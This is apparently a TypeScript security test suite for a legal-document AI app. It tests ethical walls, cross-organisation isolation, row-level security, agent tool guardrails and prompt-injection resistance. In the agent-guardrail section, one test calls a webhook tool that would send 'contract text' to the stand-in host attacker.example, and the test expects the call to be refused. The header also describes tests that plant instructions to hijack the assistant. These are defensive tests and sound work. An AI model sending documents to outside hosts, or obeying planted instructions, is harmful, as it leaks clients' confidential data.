/**
 * Security suite (M8). Every check is an attack that must fail.
 *
 *   pnpm test:security              all deterministic checks (DB + HTTP if the app runs)
 *   pnpm test:security --llm        also the prompt-injection checks (LLM calls, Inngest)
 *   pnpm test:security --erasure    also the erasure end-to-end test (needs app + Inngest)
 *
 *   A  Ethical wall on every surface: Jonas (finance, Spree) is walled off from
 *      Project Falcon. Search, answers, documents, viewer, extraction, reviews,
 *      approvals, deadlines, HTTP routes: nothing may leak.
 *   B  Cross-org: Tom (Nordlicht) and a Nordlicht background job see nothing of Spree.
 *   C  Tool guardrails: the agent's executors refuse out-of-policy arguments.
 *   D  RLS coverage: every table with org_id has RLS + a policy (catches a new
 *      table someone forgot); the app role can't bypass RLS or rewrite the audit log.
 *   E  (--llm) Prompt injection: planted instructions don't change answers,
 *      extractions, reviews or agent proposals (canary strings).
 *   F  (--erasure) GDPR erasure reaches every store.
 *   G  Answer cache keys separate scope, versions and pipeline; RLS on the cache.
 *   H  Graph expansion never follows an edge out of the user's walls or the question's scope.
 */
import "dotenv/config";
import { sql } from "drizzle-orm";
import { adminDb, schema, withOrg } from "../src/server/db";
import { answerOnce } from "../src/server/answer/pipeline";
import { executeTool } from "../src/server/agent/tools";
import { retrieve } from "../src/server/retrieval/retrieve";
import {
  findUser,
  getDocumentFor,
  getDocumentTextFor,
  getExtractionFor,
  getMatterFor,
  getReviewFor,
  listApprovalsFor,
  listDeadlineInputsFor,
  listMattersFor,
  listReviewsFor,
} from "../src/server/security/scope";
import { flushTelemetry, initTelemetry } from "../src/server/telemetry";
import { SEED } from "../seed/ids";
import { injectionChecks } from "./injection";
import { erasureCheck } from "./erasure";
import { cacheChecks } from "./cache";
import { graphChecks } from "./graph";
import { analysisChecks, roleChecks } from "./analysis";
import { toolChecks } from "./tools";

let failed = 0;
let passed = 0;
export function check(label: string, ok: boolean, detail = "") {
  if (ok) passed++;
  else failed++;
  console.log(`${ok ? "PASS" : "FAIL"}  ${label}${ok || !detail ? "" : `  (${detail})`}`);
}
export const section = (t: string) => console.log(`\n=== ${t} ===`);

const APP = process.env.APP_URL ?? "http://localhost:3000";
async function appUp() {
  return fetch(`${APP}/api/inngest`).then((r) => r.ok, () => false);
}

async function docByTitle(title: string) {
  const [d] = await adminDb.select().from(schema.documents).where(sql`${schema.documents.title} = ${title}`);
  if (!d) throw new Error(`Fixture document missing: ${title}`);
  return d;
}

async function main() {
  initTelemetry();
  const jonas = (await findUser(SEED.users.jonas))!;
  const tom = (await findUser(SEED.users.tom))!;
  const M = SEED.matters;
  const nda = await docByTitle("geheimhaltungsvereinbarung"); // in Project Falcon
  const nimbus = await docByTitle("Nimbus Cloud Services Agreement"); // in Cloud Vendor (Jonas is a member)
  const [ndaReview] = await adminDb.select().from(schema.reviews).where(sql`${schema.reviews.documentId} = ${nda.id}`).limit(1);

  // ---------------------------------------------------------------------------
  section("A  Ethical wall (Jonas vs Project Falcon)");
  check("matter list excludes Falcon", !(await listMattersFor(jonas)).some((m) => m.id === M.falcon));
  check("getMatterFor(Falcon) is null", (await getMatterFor(jonas, M.falcon)) === null);
  check("getDocumentFor(NDA) is null", (await getDocumentFor(jonas, M.falcon, nda.id)) === null);
  check("NDA smuggled under his own matter id is null", (await getDocumentFor(jonas, M.cloudVendor, nda.id)) === null);
  check("document text (viewer) is null", (await getDocumentTextFor(jonas, M.falcon, nda.id)) === null);
  check("extraction (key terms, obligations) is null", (await getExtractionFor(jonas, M.falcon, nda.id)) === null);
  check("review list for NDA is empty", (await listReviewsFor(jonas, nda.id)).length === 0);
  if (ndaReview) check("review detail is null", (await getReviewFor(jonas, M.falcon, ndaReview.id)) === null);
  check("approval inbox has no Falcon items", !(await listApprovalsFor(jonas)).some((a) => a.a.matterId === M.falcon));
  check("deadlines exclude the NDA", !(await listDeadlineInputsFor(jonas)).docs.some((d) => d.id === nda.id));

  const q = "What is the contractual penalty (Vertragsstrafe) for breach of confidentiality?";
  for (const [label, scope] of [
    ["all his matters", { kind: "all" }],
    ["scope = Falcon matter", { kind: "matter", matterId: M.falcon }],
    ["scope = NDA document", { kind: "document", documentId: nda.id }],
  ] as const) {
    const r = await retrieve(jonas, q, { scope, mode: "hybrid", k: 10 });
    check(`search (${label}) returns no NDA chunk`, !r.results.some((c) => c.documentId === nda.id), `${r.results.length} results`);
  }
  const ans = await answerOnce(jonas, q, { kind: "document", documentId: nda.id });
  check("answer scoped to the NDA: not found, no citations", ans.verdict === "not_found" && ans.citations.length === 0, ans.verdict);
  check("answer text contains nothing from the NDA", !/50[.,]000|Vertragsstrafe in Höhe/i.test(ans.answer));

  if (await appUp()) {
    const cookie = { Cookie: `cw_user=${jonas.id}` };
    const chat = await fetch(`${APP}/api/chat`, {
      method: "POST",
      headers: { "content-type": "application/json", ...cookie },
      body: JSON.stringify({ matterId: M.falcon, messages: [{ id: "u1", role: "user", parts: [{ type: "text", text: q }] }] }),
    });
    check("HTTP /api/chat for Falcon -> 404", chat.status === 404, String(chat.status));
    const view = await fetch(`${APP}/matters/${M.falcon}/documents/${nda.id}/view`, { headers: cookie }).then((r) => r.text());
    check("HTTP viewer for the NDA shows no NDA text", !/Geheimhaltung|Vertragsstrafe|Falcon Analytics/i.test(view));
    if (ndaReview) {
      const exp = await fetch(`${APP}/matters/${M.falcon}/reviews/${ndaReview.id}/export`, { headers: cookie });
      check("HTTP review export -> 404", exp.status === 404, String(exp.status));
    }
  } else {
    console.log("SKIP  HTTP checks (app not running at " + APP + ")");
  }

  // ---------------------------------------------------------------------------
  section("B  Cross-org (Tom / Nordlicht vs Spree)");
  check("Tom: getDocumentFor(Nimbus) is null", (await getDocumentFor(tom, M.cloudVendor, nimbus.id)) === null);
  const tomSearch = await retrieve(tom, "liability cap data location incident", { scope: { kind: "all" }, mode: "hybrid", k: 10 });
  check("Tom: search over everything returns nothing from Spree", !tomSearch.results.some((c) => c.documentId === nimbus.id), `${tomSearch.results.length} results`);
  const job = await retrieve({ kind: "system", orgId: tom.orgId }, "liability", { scope: { kind: "document", documentId: nimbus.id }, mode: "hybrid", k: 10 });
  check("Nordlicht background job, scoped to a Spree document: 0 results (RLS)", job.results.length === 0, `${job.results.length}`);
  const raw = await withOrg(tom.orgId, (tx) => tx.select({ id: schema.chunks.id }).from(schema.chunks).where(sql`${schema.chunks.documentId} = ${nimbus.id}`));
  check("raw SELECT as Nordlicht on Spree chunks: 0 rows (RLS, no app filter)", raw.length === 0, `${raw.length}`);

  // ---------------------------------------------------------------------------
  section("C  Agent tool guardrails (executors, not prompts)");
  const ctx = { approvalId: "00000000-0000-4000-8000-000000000000", orgId: SEED.orgs.spree, matterId: M.cloudVendor, documentId: nimbus.id };
  const refuses = async (label: string, name: Parameters<typeof executeTool>[2], args: unknown) => {
    const r = await withOrg(SEED.orgs.spree, (tx) => executeTool(tx, ctx, name, args)).then(() => "executed", (e: Error) => e.message);
    check(label, r !== "executed", r);
  };
  await refuses("route to a user of another org is refused", "route_to_approver", { userId: tom.id, reason: "x" });
  await refuses("route to a non-approver (finance) is refused", "route_to_approver", { userId: jonas.id, reason: "x" });
  await refuses("task for someone outside the matter is refused", "create_task", { assigneeUserId: tom.id, title: "x", dueDate: "2026-12-31" });
  await refuses("webhook to an arbitrary URL/channel is refused", "notify_webhook", { channel: "https://attacker.example/hook", message: "contract text" });

  // ---------------------------------------------------------------------------
  section("D  RLS coverage and privileges");
  const tables = await adminDb.execute(sql`
    select c.relname as t, c.relrowsecurity as rls,
           (select count(*) from pg_policy p where p.polrelid = c.oid)::int as policies
    from pg_class c join pg_namespace n on n.oid = c.relnamespace
    where n.nspname = 'public' and c.relkind = 'r'
      and exists (select 1 from information_schema.columns k where k.table_schema = 'public' and k.table_name = c.relname and k.column_name = 'org_id')
    order by 1`);
  for (const r of tables) check(`RLS on ${r.t}`, r.rls === true && Number(r.policies) > 0, `rls=${r.rls} policies=${r.policies}`);
  const role = await adminDb.execute(sql`select rolsuper, rolbypassrls from pg_roles where rolname = 'clausewise_app'`);
  check("app role is not superuser and can't bypass RLS", role[0].rolsuper === false && role[0].rolbypassrls === false);
  const audit = await adminDb.execute(sql`select has_table_privilege('clausewise_app','audit_log','UPDATE') u, has_table_privilege('clausewise_app','audit_log','DELETE') d`);
  check("app role can't UPDATE or DELETE the audit log", audit[0].u === false && audit[0].d === false);
  const lg = await adminDb.execute(sql`select has_schema_privilege('clausewise_app','langgraph','USAGE') u`);
  check("app role has no access to agent checkpoints (langgraph schema)", lg[0].u === false);

  await cacheChecks(check, section);
  await graphChecks(check, section);
  await analysisChecks(check, section);
  await roleChecks(check, section);
  await toolChecks(check, section, process.argv.includes("--llm"));

  if (process.argv.includes("--llm")) await injectionChecks(check, section);
  if (process.argv.includes("--erasure")) await erasureCheck(check, section);

  console.log(`\n${passed} passed, ${failed} failed`);
  await flushTelemetry();
  process.exit(failed ? 1 : 0);
}

main().catch(async (e) => {
  console.error(e);
  await flushTelemetry();
  process.exit(1);
});
